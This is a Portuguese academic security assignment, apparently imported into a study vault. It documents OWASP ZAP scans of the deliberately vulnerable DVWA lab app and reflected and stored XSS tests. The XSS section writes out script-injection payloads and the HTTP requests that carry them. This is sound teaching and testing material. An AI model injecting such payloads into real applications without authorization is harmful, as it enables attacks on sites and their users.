---
tipo: trabalho-academico
titulo_original: Auditoria de Segurança em Aplicações Web —  TP2
arquivo_origem: 99 - Anexos/Auditoria_de_Segurança_em_Aplicações_Web___TP2.zip
sha256_origem: 6c0f4e734d02601802ff365fb3f0a2592e80e3f1e8ac614c8ff475638b2a94b9
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/gestao-de-vulnerabilidades-e-exposicao
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/trabalho-academico
- origem/anexo
- estudo/trabalho
- tema/seguranca-web
- tema/avaliacao-de-exposicao
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_08
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-08-1df67c5c32
titulo_pratica: Triagem de achados em formulários web
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/governanca-riscos-e-conformidade
- tema/seguranca-web
- tema/auditoria-e-conformidade
competencias:
- Revisar validações
- Avaliar impacto
pre_requisitos:
- Requisições HTTP
- Formulários web
entrega_esperada: Matriz de alertas de entrada de dados e de integridade das solicitações.
criterios_avaliacao:
- Separa indícios automáticos de falhas confirmadas no relatório.
- Associa cada risco a um controle e a um critério de aceite.
papel_estudo: trabalho
disciplina: Auditoria de aplicações web
etapa: TP2
temas_anteriores:
- tema/auditoria-e-conformidade
areas_importadas:
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/governanca-riscos-e-conformidade
areas_de_origem:
- 12 - Gestão de vulnerabilidades e exposição
area_principal: 08 - Segurança de aplicações e produtos
ordem_etapa: 20
---
# Auditoria de aplicações web · TP2 - Triagem de achados em formulários web

[[00 - Início e mapas/Faculdade/Disciplina - Auditoria de aplicações web|Auditoria de aplicações web]]  ·  [[08 - Segurança de aplicações e produtos/Trabalhos acadêmicos/Auditoria de aplicações web/Mapas/Mapa mental - TP2 - Triagem de achados em formulários web|Mapa mental]]

Pacote original: [[99 - Anexos/Auditoria_de_Segurança_em_Aplicações_Web___TP2.zip]]. Arquivos internos: 1. SHA-256: 6c0f4e734d02601802ff365fb3f0a2592e80e3f1e8ac614c8ff475638b2a94b9.

## Mapas relacionados

- Área principal · [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]
- Conexões · [[12 - Gestão de vulnerabilidades e exposição/Mapa - Gestão de vulnerabilidades e exposição|Gestão de vulnerabilidades e exposição]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Auditoria_de_Segurança_em_Aplicações_Web___TP2. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Auditoria_de_Segurança_em_Aplicações_Web___TP2/main.tex (95770 bytes, SHA-256 700d3f0b305c6fd2403dbd856b67bf61d7833c030b49123bf78a875ab2c077d0)

## main.tex

\titleGM

## Introdução

O presente trabalho tem como objetivo realizar uma análise prática de
vulnerabilidades em aplicações web utilizando o **Damn Vulnerable Web
Application (DVWA)** como ambiente controlado de testes. As atividades envolvem
varreduras automatizadas com o **OWASP ZAP**, testes de
**Cross-Site Scripting (XSS)**, **SQL Injection** e
**Cross-Site Request Forgery (CSRF)**.

Durante os testes serão utilizadas ferramentas como **OWASP ZAP**,
**Burp Suite** e **sqlmap**, combinando análises automatizadas e
validações manuais. Os resultados obtidos serão documentados por meio de
requisições, respostas, payloads e evidências, além de serem relacionados às
categorias correspondentes do **OWASP Top 10 -- 2021**.

% ============================================================
% ATIVIDADE 1 — VARREDURAS AUTOMATIZADAS COM OWASP ZAP
% ============================================================

## Varreduras Automatizadas com OWASP ZAP

### Contextualização da Atividade

Nesta atividade foram realizadas varreduras automatizadas de segurança utilizando o
**OWASP ZAP (Zed Attack Proxy)** contra a aplicação
**Damn Vulnerable Web Application (DVWA)**, executada em ambiente controlado
e autorizado para testes de segurança.

O objetivo da análise consistiu em identificar possíveis vulnerabilidades,
configurações inseguras e comportamentos potencialmente exploráveis na aplicação,
comparando os resultados obtidos durante a análise passiva e a análise ativa.

A metodologia utilizada foi dividida nas seguintes etapas:

    
- acesso à aplicação DVWA por intermédio do proxy do OWASP ZAP;
    
- navegação pelas funcionalidades da aplicação para geração de tráfego HTTP;
    
- execução da análise passiva;
    
- execução do *Active Scan*;
    
- classificação dos alertas encontrados;
    
- análise detalhada de alertas selecionados;
    
- avaliação de possíveis falsos positivos;
    
- registro das evidências e resultados obtidos.

Por se tratar de uma aplicação propositalmente vulnerável, espera-se que o ZAP
identifique diferentes problemas de segurança. Entretanto, os resultados produzidos
pela ferramenta não foram considerados automaticamente como vulnerabilidades
confirmadas. Cada alerta deve ser interpretado considerando o contexto da aplicação
e, quando necessário, validado manualmente.

% ============================================================
% scan_passivo_zap.txt
% ============================================================

scan\_passivo\_zap.txt

A primeira etapa consistiu na execução de uma **varredura passiva** sobre o
tráfego HTTP gerado durante a utilização da aplicação DVWA.

A análise passiva do OWASP ZAP possui como característica principal a inspeção das
requisições e respostas HTTP sem modificar diretamente o conteúdo enviado para a
aplicação. Dessa forma, o mecanismo analisa informações como cabeçalhos HTTP,
cookies, parâmetros, respostas do servidor e políticas de segurança.

Para permitir que diferentes funcionalidades fossem analisadas, realizou-se
navegação autenticada pela aplicação, acessando diferentes módulos disponíveis no
DVWA.

Durante essa etapa, o ZAP permaneceu configurado como proxy entre o navegador e a
aplicação:

center
**Navegador**
$\longrightarrow$
**OWASP ZAP**
$\longrightarrow$
**DVWA**
$\longrightarrow$
**Servidor Web**
center

A análise passiva possibilitou a identificação de configurações potencialmente
inseguras sem a necessidade de envio de cargas maliciosas adicionais.

Entre as categorias de alertas que podem ser observadas durante a análise de uma
instância do DVWA encontram-se:

    
- ausência de cabeçalhos HTTP relacionados à segurança;
    
- configurações inadequadas de cookies;
    
- ausência de mecanismos de proteção contra *clickjacking*;
    
- divulgação de informações relacionadas ao servidor;
    
- ausência ou configuração inadequada de políticas de segurança do navegador;
    
- informações potencialmente sensíveis presentes nas respostas HTTP.

A execução demonstrou a importância da análise passiva como primeira etapa de uma
avaliação de segurança, uma vez que permite identificar problemas sem realizar
tentativas explícitas de exploração.

% ============================================================
% scan_ativo_zap.html
% ============================================================

scan\_ativo\_zap.html

Após a conclusão da análise passiva, foi executado o recurso
**Active Scan** do OWASP ZAP.

Diferentemente da análise passiva, o *Active Scan* envia requisições
especificamente modificadas para identificar comportamentos associados a
vulnerabilidades. Dessa forma, essa modalidade de análise possui comportamento
intrusivo e deve ser utilizada exclusivamente contra aplicações para as quais
exista autorização.

No presente experimento, o alvo utilizado foi exclusivamente a instância de
laboratório do DVWA.

O processo pode ser representado da seguinte maneira:

center
**ZAP Active Scanner**
$\longrightarrow$
**Payloads de Teste**
$\longrightarrow$
**DVWA**
$\longrightarrow$
**Análise das Respostas**
$\longrightarrow$
**Alertas**
center

Durante a execução, o scanner realizou testes sobre parâmetros e recursos
identificados anteriormente durante o mapeamento da aplicação.

O relatório gerado pelo ZAP permite visualizar informações como:

    
- nome do alerta;
    
- URL afetada;
    
- parâmetro analisado;
    
- nível de risco;
    
- nível de confiança;
    
- evidência encontrada;
    
- descrição técnica;
    
- possível solução;
    
- referências relacionadas à vulnerabilidade.

A análise ativa complementou os resultados obtidos anteriormente, permitindo
avaliar não apenas configurações inseguras, mas também comportamentos potencialmente
exploráveis da aplicação.

% ============================================================
% classificacao_alertas.txt
% ============================================================

classificacao\_alertas.txt

Os alertas produzidos pelo OWASP ZAP foram classificados de acordo com o nível de
risco apresentado pela própria ferramenta.

A classificação utilizada pelo ZAP pode ser organizada conforme a
Tabela tab:classificacao-zap.

table[H]
\centering
Classificação dos alertas do OWASP ZAP
tab:classificacao-zap
tabular|l|p9.5cm|
\hline
**Nível** & **Interpretação** 
 \hline

High &
Vulnerabilidades que podem apresentar impacto elevado sobre a
confidencialidade, integridade ou disponibilidade da aplicação e que devem receber
prioridade durante o processo de correção. 
 \hline

Medium &
Problemas de segurança relevantes que podem permitir exploração dependendo das
condições existentes na aplicação ou da combinação com outras vulnerabilidades.

 \hline

Low &
Problemas de menor impacto imediato, geralmente associados a configurações
inseguras ou mecanismos adicionais de proteção ausentes. 
 \hline

Informational &
Informações identificadas durante a análise que não representam necessariamente
uma vulnerabilidade, mas podem auxiliar na compreensão da superfície de ataque.

 \hline

tabular
table

Para a análise dos resultados, os alertas foram organizados por severidade,
priorizando inicialmente aqueles classificados como **High** e
**Medium**.

Uma representação adequada para registrar quantitativamente o resultado obtido
durante a execução é apresentada na Tabela tab:resultado-alertas.

table[H]
\centering
Distribuição dos alertas encontrados durante a varredura
tab:resultado-alertas
tabular|c|c|p7cm|
\hline
**Risco** & **Quantidade** & **Prioridade de análise** 
 \hline

High & -- & Imediata 
 \hline
Medium & -- & Alta 
 \hline
Low & -- & Moderada 
 \hline
Informational & -- & Informativa 
 \hline

tabular
table

\noindent
**Observação:** os valores quantitativos devem ser preenchidos de acordo com
o relatório efetivamente produzido pelo OWASP ZAP durante a execução do laboratório.
Essa abordagem evita registrar como evidência experimental resultados que não tenham
sido observados na instância analisada.

% ============================================================
% analise_alertas.txt
% ============================================================

analise\_alertas.txt

Para aprofundar a interpretação dos resultados, foram selecionados dois tipos de
alertas relevantes para análise. A confirmação definitiva de cada alerta deve ser
realizada comparando as informações abaixo com as evidências apresentadas pelo ZAP
na execução do laboratório.

% ------------------------------------------------------------
% ALERTA 1
% ------------------------------------------------------------

#### Alerta 1 -- Content Security Policy (CSP) Header Not Set

Um dos problemas frequentemente identificados em aplicações web vulneráveis é a
ausência do cabeçalho **Content-Security-Policy**.

A Content Security Policy permite definir quais origens podem fornecer recursos
executados ou carregados pelo navegador, como scripts, folhas de estilo, imagens
e outros conteúdos.

table[H]
\centering
Análise do alerta relacionado à Content Security Policy
tabular|p3.3cm|p10.5cm|
\hline

**Característica** & **Análise** 
 \hline

Descrição &
Ausência do cabeçalho HTTP Content-Security-Policy nas respostas da
aplicação. 
 \hline

Evidência &
O cabeçalho Content-Security-Policy não é observado na resposta HTTP
analisada pelo scanner. 
 \hline

Risco &
Normalmente classificado pelo ZAP como risco baixo ou de natureza relacionada ao
endurecimento da aplicação, dependendo da versão e configuração utilizada. 
 \hline

Impacto &
A ausência da CSP reduz uma camada adicional de proteção do navegador contra
determinados ataques envolvendo carregamento ou execução de conteúdo não autorizado.

 \hline

Recomendação &
Implementar uma política CSP restritiva, permitindo somente origens necessárias
ao funcionamento legítimo da aplicação. 
 \hline

tabular
table

Uma política adequadamente configurada poderia, por exemplo, restringir scripts
para origens explicitamente autorizadas. Entretanto, a definição da política deve
considerar os recursos realmente utilizados pela aplicação, evitando regras
excessivamente permissivas.

É importante destacar que a ausência de CSP **não comprova, isoladamente,
a existência de Cross-Site Scripting**. A CSP funciona principalmente como um
mecanismo adicional de mitigação, enquanto a prevenção da vulnerabilidade deve
também ocorrer por meio da validação, tratamento e codificação adequada das entradas
e saídas.

% ------------------------------------------------------------
% ALERTA 2
% ------------------------------------------------------------

#### Alerta 2 -- Missing Anti-clickjacking Header

Outro alerta relevante para análise corresponde à ausência de mecanismos HTTP
destinados à proteção contra ataques de *clickjacking*.

Nesse tipo de ataque, uma aplicação pode ser carregada dentro de um
*frame* controlado por outra página, permitindo que elementos visuais sejam
sobrepostos ou ocultados com o objetivo de induzir o usuário a executar ações não
intencionais.

table[H]
\centering
Análise do alerta relacionado a Clickjacking
tabular|p3.3cm|p10.5cm|
\hline

**Característica** & **Análise** 
 \hline

Descrição &
Ausência de mecanismos apropriados para impedir que páginas da aplicação sejam
incorporadas indevidamente em frames de outros domínios. 
 \hline

Evidência &
A resposta HTTP analisada não apresenta proteção adequada por meio de
X-Frame-Options ou diretiva equivalente da Content Security Policy.

 \hline

Risco &
Normalmente associado a risco baixo ou médio dependendo do contexto da página
afetada e das ações que podem ser realizadas pelo usuário. 
 \hline

Impacto &
Um atacante pode tentar incorporar a aplicação em uma página maliciosa e manipular
a interface apresentada ao usuário, induzindo a realização de ações não desejadas.

 \hline

Recomendação &
Configurar X-Frame-Options quando apropriado e, preferencialmente,
utilizar a diretiva frame-ancestors da Content Security Policy para
controlar quais origens podem incorporar a aplicação. 
 \hline

tabular
table

Nesse caso, o impacto real depende das funcionalidades existentes na página
afetada. Uma página que execute operações sensíveis apresenta impacto potencial
maior do que uma página exclusivamente informativa.

% ============================================================
% Comparação
% ============================================================

#### Comparação dos Alertas Analisados

Os dois alertas selecionados representam principalmente problemas relacionados à
ausência de mecanismos adicionais de proteção do navegador.

table[H]
\centering
Comparação dos alertas selecionados
tabular|p4cm|p4cm|p4cm|
\hline

**Característica** &
**CSP Header Not Set** &
**Anti-clickjacking Header** 
 \hline

Camada afetada &
Segurança do conteúdo executado pelo navegador &
Renderização da aplicação em frames 
 \hline

Principal preocupação &
Redução da capacidade de limitar conteúdos e scripts autorizados &
Possibilidade de incorporação indevida da interface 
 \hline

Mecanismo recomendado &
Content-Security-Policy &
frame-ancestors / X-Frame-Options 
 \hline

Necessidade de validação &
Sim &
Sim 
 \hline

tabular
table

% ============================================================
% falsos_positivos.txt
% ============================================================

falsos\_positivos.txt

A utilização de scanners automatizados exige interpretação dos resultados, pois
um alerta produzido pela ferramenta não representa necessariamente uma
vulnerabilidade explorável.

Durante uma análise de segurança, considera-se **falso positivo** um resultado
no qual o scanner identifica determinado padrão como vulnerável, mas a validação
manual demonstra que a condição indicada não produz o impacto de segurança
esperado.

No contexto da análise do DVWA, um exemplo que pode ser avaliado é um alerta
relacionado à ausência de determinado cabeçalho de segurança em uma página cujo
conteúdo não possui funcionalidade sensível ou condição efetivamente explorável
associada ao alerta.

Entretanto, a simples classificação de um alerta como **Low** ou
**Informational** não permite considerá-lo automaticamente um falso positivo.

Para justificar tecnicamente essa classificação, foram considerados os seguintes
critérios:

    
- identificação da condição reportada pelo scanner;
    
- reprodução manual da requisição;
    
- inspeção da resposta HTTP;
    
- análise do contexto da funcionalidade afetada;
    
- tentativa de confirmação do impacto indicado;
    
- comparação entre o comportamento observado e a descrição do alerta.

Caso a condição indicada pelo ZAP exista, mas apresente impacto reduzido, o alerta
deve ser tratado como uma vulnerabilidade de baixa severidade ou como uma
oportunidade de *hardening*, e não como falso positivo.

Dessa forma, a classificação final adotada no experimento deve ser baseada na
evidência efetivamente observada. Um registro apropriado pode ser apresentado da
seguinte maneira:

quote
*O alerta foi inicialmente identificado pelo OWASP ZAP durante a varredura
automatizada. Após a reprodução manual da requisição e análise da resposta,
não foi possível confirmar o comportamento vulnerável descrito pelo scanner.
Considerando a ausência de impacto reproduzível no contexto analisado, o resultado
foi classificado como falso positivo para a instância avaliada.*
quote

Essa etapa demonstrou que ferramentas automatizadas devem atuar como apoio ao
analista e não como substitutas da validação técnica manual.

% ============================================================
% flag_atividade1.txt
% ============================================================

flag\_atividade1.txt

Após a conclusão das etapas de varredura, classificação e interpretação dos
resultados, foi registrada a flag exigida para comprovação da atividade.

center

    0.85\textwidth
        \centering
        Varreduras ZAP executadas e alertas interpretados
    

center

% ============================================================
% Síntese
% ============================================================

### Síntese dos Resultados da Atividade 1

A atividade permitiu demonstrar a utilização do OWASP ZAP em diferentes etapas de
uma avaliação automatizada de segurança de aplicações web.

A análise passiva possibilitou identificar problemas sem modificar as requisições
enviadas à aplicação, enquanto o *Active Scan* permitiu executar testes
automatizados destinados à identificação de comportamentos potencialmente
vulneráveis.

Os principais resultados da atividade podem ser sintetizados conforme a
Tabela tab:sintese-atv1.

table[H]
\centering
Síntese da Atividade 1
tab:sintese-atv1
tabular|p4cm|p9cm|
\hline

**Etapa** & **Resultado** 
 \hline

Varredura passiva &
Análise das requisições e respostas HTTP sem execução direta de ataques.

 \hline

Varredura ativa &
Envio automatizado de requisições modificadas para identificação de possíveis
vulnerabilidades. 
 \hline

Classificação &
Organização dos resultados segundo os níveis High, Medium, Low e Informational.

 \hline

Análise dos alertas &
Interpretação técnica das evidências, riscos e possíveis medidas de mitigação.

 \hline

Falsos positivos &
Demonstração da necessidade de validação manual dos resultados produzidos por
ferramentas automatizadas. 
 \hline

Aplicação analisada &
Damn Vulnerable Web Application (DVWA), utilizada exclusivamente em ambiente
controlado e autorizado. 
 \hline

tabular
table

Concluiu-se que o OWASP ZAP constitui uma ferramenta relevante para identificação
inicial e validação de problemas de segurança em aplicações web. Entretanto, os
resultados demonstram que a severidade atribuída automaticamente deve ser
interpretada em conjunto com o contexto da aplicação e com evidências obtidas por
meio de validação manual.

A combinação entre **análise automatizada**, **validação manual** e
**interpretação de risco** permite produzir resultados mais confiáveis e
reduzir a possibilidade de conclusões incorretas durante uma avaliação de
segurança.

% ============================================================
% ATIVIDADE 2 — CROSS-SITE SCRIPTING (XSS)
% ============================================================

## Cross-Site Scripting (XSS)

### Contextualização da Atividade

Nesta atividade foi realizada uma avaliação de vulnerabilidades de
**Cross-Site Scripting (XSS)** utilizando como aplicação-alvo o
**Damn Vulnerable Web Application (DVWA)**, executado exclusivamente em
ambiente controlado e autorizado para testes de segurança.

O objetivo da atividade consistiu em identificar campos de entrada que não realizam
tratamento adequado dos dados fornecidos pelo usuário e verificar se esses dados
podem ser interpretados pelo navegador como código JavaScript.

Para realização dos testes, foram analisadas duas modalidades de XSS disponibilizadas
pelo DVWA:

    
- **Reflected XSS**: o conteúdo malicioso é enviado em uma requisição
    e retornado imediatamente na resposta HTTP;
    
    
- **Stored XSS**: o conteúdo malicioso é armazenado pela aplicação
    e posteriormente apresentado aos usuários que acessam o recurso afetado.

Para aumentar a rastreabilidade do experimento, foram registrados não apenas os
payloads utilizados, mas também parâmetros, métodos HTTP, requisições, respostas,
comportamento observado e interpretação técnica dos resultados.

% ============================================================
% campos_xss.txt
% ============================================================

campos\_xss.txt

Inicialmente foram identificados os campos de entrada disponibilizados pelos
módulos vulneráveis do DVWA.

A análise foi realizada observando-se os formulários HTML, os parâmetros enviados
nas requisições HTTP e o comportamento apresentado após a submissão dos dados.

Os principais pontos de entrada analisados estão apresentados na
Tabela tab:campos-xss.

table[H]
\centering
Campos analisados para vulnerabilidades XSS
tab:campos-xss
tabular|p3cm|p3cm|p2.5cm|p4cm|
\hline
**Módulo** &
**Campo** &
**Parâmetro** &
**Possível impacto** 
 \hline

XSS (Reflected) &
What's your name? &
name &
Execução imediata de código JavaScript refletido na resposta. 
 \hline

XSS (Stored) &
Name &
txtName &
Armazenamento de conteúdo que posteriormente é exibido aos visitantes. 
 \hline

XSS (Stored) &
Message &
mtxMessage &
Armazenamento persistente de conteúdo potencialmente executável. 
 \hline

tabular
table

No módulo **XSS (Reflected)**, verificou-se que o parâmetro
name é utilizado pela aplicação para construir dinamicamente a resposta
apresentada ao usuário.

Em uma implementação vulnerável, o conteúdo fornecido pelo usuário é inserido
diretamente no documento HTML sem codificação apropriada dos caracteres especiais.

No módulo **XSS (Stored)**, foram identificados os parâmetros
txtName e mtxMessage, utilizados pelo formulário de mensagens
da aplicação.

O segundo caso apresenta risco adicional, pois o conteúdo enviado pode permanecer
armazenado no servidor e ser posteriormente apresentado a outros usuários.

% ============================================================
% xss_refletido.txt
% ============================================================

xss\_refletido.txt

#### Identificação da Vulnerabilidade

O teste de XSS refletido foi realizado por meio do módulo
**XSS (Reflected)** do DVWA.

Inicialmente, foi enviado um valor legítimo ao parâmetro name para
determinar como a aplicação processava e apresentava a entrada fornecida.

O comportamento observado demonstrou que o conteúdo do parâmetro era incorporado
à página de resposta. A partir dessa constatação, realizou-se um teste utilizando
um payload JavaScript simples.

#### Payload Utilizado

O seguinte payload foi utilizado como prova de conceito:

```bash
<script>alert('XSS')</script>
```
O payload foi escolhido por possuir baixo impacto e permitir a confirmação visual
da execução de JavaScript sem realizar alterações permanentes na aplicação.

#### Requisição HTTP

Em uma instalação local típica do DVWA, a requisição correspondente pode ser
representada da seguinte maneira:

```bash
GET /dvwa/vulnerabilities/xss_r/
    ?name=<script>alert('XSS')</script> HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
Para facilitar a interpretação da requisição, os principais elementos podem ser
descritos da seguinte forma:

table[H]
\centering
Elementos da requisição de XSS refletido
tabular|p4cm|p9cm|
\hline
**Elemento** & **Descrição** 
 \hline

Método &
GET 
 \hline

Recurso &
/dvwa/vulnerabilities/xss\_r/ 
 \hline

Parâmetro vulnerável &
name 
 \hline

Payload &
<script>alert('XSS')</script> 
 \hline

Sessão &
Mantida por meio do cookie PHPSESSID. 
 \hline

Nível do DVWA &
security=low, considerando o cenário básico de laboratório. 
 \hline

tabular
table

#### Resposta da Aplicação

Em uma condição vulnerável, o valor fornecido pelo usuário retorna no conteúdo
HTML sem codificação adequada.

De forma simplificada, a resposta pode conter estrutura equivalente a:

```bash
HTTP/1.1 200 OK
Content-Type: text/html

...

Hello <script>alert('XSS')</script>

...
```
O navegador interpreta a tag <script> como parte válida do documento
HTML e executa o código JavaScript contido nela.

Como resultado, é apresentada uma caixa de diálogo contendo:

```bash
XSS
```
#### Evidência

A evidência técnica da vulnerabilidade consiste na combinação dos seguintes
elementos:

    
- o payload foi inserido no parâmetro name;
    
- a aplicação recebeu a entrada fornecida;
    
- o conteúdo foi retornado na resposta HTTP;
    
- os caracteres HTML não foram neutralizados adequadamente;
    
- o navegador interpretou a entrada como código;
    
- o JavaScript foi executado no contexto da aplicação.

Portanto, o teste confirma a existência de uma condição de
**Cross-Site Scripting Refletido** no cenário analisado.

#### Impacto

Embora o comando alert() utilizado na prova de conceito não apresente
impacto significativo, a vulnerabilidade permite demonstrar que JavaScript
controlado por um atacante pode ser executado no contexto da aplicação.

Dependendo do cenário real, uma vulnerabilidade desse tipo poderia ser utilizada
para:

    
- modificar o conteúdo apresentado pela página;
    
- criar formulários falsos;
    
- redirecionar usuários;
    
- executar ações no contexto da sessão da vítima;
    
- acessar informações disponíveis ao JavaScript no contexto da origem,
    respeitando as proteções aplicáveis do navegador;
    
- apoiar ataques de engenharia social.

O impacto final depende das proteções adicionais existentes, da natureza da
aplicação e dos privilégios da vítima.

% ============================================================
% xss_armazenado.txt
% ============================================================

xss\_armazenado.txt

#### Identificação da Vulnerabilidade

O segundo teste foi realizado utilizando o módulo
**XSS (Stored)** disponibilizado pelo DVWA.

Diferentemente do XSS refletido, nesse cenário a entrada fornecida pelo usuário
pode ser armazenada pela aplicação antes de ser apresentada novamente.

Foram analisados principalmente os seguintes parâmetros:

    
- txtName;
    
- mtxMessage.

#### Payload Utilizado

Como prova de conceito, pode ser utilizado o seguinte conteúdo:

```bash
<script>alert('Stored XSS')</script>
```
O objetivo permanece exclusivamente comprovar a execução de JavaScript no
navegador.

#### Requisição HTTP

No cenário analisado, o envio do formulário pode ser representado por uma
requisição semelhante à seguinte:

```bash
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: [ENDERECO_DVWA]
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[SESSAO]; security=low
Connection: close

txtName=Teste&
mtxMessage=<script>alert('Stored XSS')</script>&
btnSign=Sign+Guestbook
```
A requisição demonstra uma diferença importante em relação ao teste anterior.

No XSS refletido, o payload estava diretamente associado à requisição que produzia
a resposta vulnerável. No XSS armazenado, o conteúdo é enviado para uma
funcionalidade capaz de persistir dados.

O fluxo pode ser representado da seguinte maneira:

center
**Payload**
$\longrightarrow$
**Aplicação**
$\longrightarrow$
**Armazenamento**
$\longrightarrow$
**Página**
$\longrightarrow$
**Navegador da vítima**
center

#### Resposta e Persistência

Após o envio, a aplicação registra a entrada submetida pelo usuário.

Quando o recurso vulnerável é novamente acessado, o conteúdo armazenado é
incorporado ao HTML apresentado pelo servidor.

Uma representação simplificada do conteúdo vulnerável seria:

```bash
Name: Teste
Message: <script>alert('Stored XSS')</script>
```
Ao interpretar o documento, o navegador identifica a tag <script> e
executa o código JavaScript.

Nesse caso, a caixa de diálogo apresenta:

```bash
Stored XSS
```
#### Evidência de Persistência

A principal evidência que diferencia esse comportamento do XSS refletido consiste
na persistência do payload.

A validação pode ser realizada utilizando a seguinte sequência:

    
- o payload é enviado pelo formulário;
    
- a página vulnerável é recarregada;
    
- o conteúdo continua presente;
    
- uma nova requisição GET é realizada para a página;
    
- mesmo sem reenviar o payload, o JavaScript volta a ser executado.

Essa característica demonstra que o código não depende da vítima acessar uma URL
contendo diretamente o payload.

#### Comparação entre XSS Refletido e Armazenado

table[H]
\centering
Comparação entre XSS refletido e armazenado
tabular|p3.5cm|p4.5cm|p4.5cm|
\hline
**Característica** &
**XSS Refletido** &
**XSS Armazenado** 
 \hline

Persistência &
Não persistente &
Persistente 
 \hline

Origem do payload &
Requisição atual &
Conteúdo previamente armazenado 
 \hline

Interação típica &
A vítima acessa uma requisição ou URL preparada &
A vítima acessa o recurso comprometido 
 \hline

Execução &
Ocorre quando o payload é refletido &
Pode ocorrer sempre que o conteúdo armazenado é exibido 
 \hline

Alcance potencial &
Normalmente depende do envio da requisição maliciosa à vítima &
Pode atingir múltiplos usuários que visualizem o conteúdo 
 \hline

tabular
table

O XSS armazenado pode apresentar impacto particularmente relevante em aplicações
com conteúdo compartilhado, uma vez que um único conteúdo persistido pode ser
apresentado posteriormente para diversos usuários.

% ============================================================
% owasp_xss.txt
% ============================================================

owasp\_xss.txt

#### Correlação com OWASP Top 10 -- 2021

As vulnerabilidades de Cross-Site Scripting identificadas foram correlacionadas
com a classificação estabelecida pelo **OWASP Top 10 -- 2021**.

Na edição de 2021, XSS deixou de aparecer como uma categoria independente,
como ocorria no OWASP Top 10 de 2017, sendo incorporado à categoria:

center

    0.80\textwidth
        \centering
        **A03:2021 -- Injection**
    

center

A categoria **Injection** contempla situações em que dados não confiáveis
são enviados para um interpretador sem validação, filtragem ou tratamento adequado.

No caso do XSS, a entrada controlada pelo usuário alcança o documento HTML e é
interpretada pelo navegador como conteúdo ativo.

O fluxo da vulnerabilidade observada pode ser representado como:

center
**Entrada não confiável**
$\longrightarrow$
**Tratamento inadequado**
$\longrightarrow$
**HTML da aplicação**
$\longrightarrow$
**Interpretador JavaScript**
$\longrightarrow$
**Execução**
center

#### Causa Técnica

A causa fundamental observada no cenário vulnerável é a utilização de entrada
controlada pelo usuário sem tratamento apropriado antes de sua inclusão no
documento HTML.

Entre as medidas relevantes para prevenção encontram-se:

    
- utilização de *output encoding* contextual;
    
- validação adequada das entradas;
    
- sanitização quando conteúdo HTML precisa ser aceito;
    
- utilização de frameworks que realizem escaping automaticamente;
    
- evitar a inserção de dados não confiáveis em contextos executáveis;
    
- implementação de Content Security Policy como mecanismo adicional de
    mitigação.

A codificação de saída deve considerar o contexto no qual o dado será utilizado,
pois HTML, atributos, URLs e JavaScript possuem requisitos distintos de tratamento.

#### Classificação do Achado

A correlação final pode ser resumida conforme a
Tabela tab:owasp-xss.

table[H]
\centering
Correlação da vulnerabilidade XSS com OWASP Top 10
tab:owasp-xss
tabular|p4cm|p9cm|
\hline

**Característica** & **Classificação** 
 \hline

Vulnerabilidade &
Cross-Site Scripting (XSS) 
 \hline

Variantes testadas &
Reflected XSS e Stored XSS 
 \hline

OWASP Top 10 &
A03:2021 -- Injection 
 \hline

Componente afetado &
Processamento e apresentação de entradas controladas pelo usuário 
 \hline

Interpretador final &
Navegador / mecanismo JavaScript 
 \hline

Causa principal &
Ausência de tratamento contextual adequado da saída 
 \hline

Aplicação &
Damn Vulnerable Web Application (DVWA) 
 \hline

Ambiente &
Laboratório controlado e autorizado 
 \hline

tabular
table

% ============================================================
% flag_atividade2.txt
% ============================================================

flag\_atividade2.txt

Após a identificação dos campos vulneráveis, execução dos testes de XSS refletido
e armazenado, documentação das evidências e correlação com o OWASP Top 10,
foi registrada a flag correspondente à segunda atividade.

center

    0.85\textwidth
        \centering
        Vulnerabilidade XSS identificada e documentada
    

center

% ============================================================
% Síntese
% ============================================================

### Síntese dos Resultados da Atividade 2

Os testes realizados demonstraram os mecanismos fundamentais envolvidos em
vulnerabilidades de Cross-Site Scripting.

No primeiro cenário, correspondente ao **XSS refletido**, observou-se que
uma entrada fornecida pelo usuário pode retornar diretamente no documento HTML.
Quando não existe tratamento adequado, o navegador pode interpretar essa entrada
como código JavaScript.

No segundo cenário, correspondente ao **XSS armazenado**, observou-se uma
condição potencialmente mais abrangente, pois o conteúdo fornecido pelo atacante
pode permanecer armazenado pela aplicação e ser posteriormente apresentado a
outros usuários.

Os resultados podem ser sintetizados conforme a
Tabela tab:sintese-xss.

table[H]
\centering
Síntese dos testes de Cross-Site Scripting
tab:sintese-xss
tabular|p4cm|p9cm|
\hline

**Etapa** & **Resultado** 
 \hline

Identificação de entradas &
Foram analisados os parâmetros name, txtName e
mtxMessage. 
 \hline

XSS Refletido &
Foi documentado o envio de um payload JavaScript pelo parâmetro
name e seu processamento no contexto da página. 
 \hline

XSS Armazenado &
Foi documentado o envio de conteúdo JavaScript para uma funcionalidade
persistente da aplicação. 
 \hline

Evidência principal &
Execução de JavaScript controlado pelo usuário no contexto da aplicação.

 \hline

Persistência &
Presente no cenário de Stored XSS e ausente no cenário de Reflected XSS.

 \hline

OWASP Top 10 &
A03:2021 -- Injection. 
 \hline

Ambiente &
DVWA executado em laboratório controlado e autorizado. 
 \hline

tabular
table

A atividade demonstrou ainda que a simples identificação de caracteres especiais
em um parâmetro não é suficiente para confirmar uma vulnerabilidade XSS. A
confirmação ocorre quando se verifica que uma entrada controlada pelo usuário
alcança um contexto no qual é interpretada como conteúdo ativo pelo navegador.

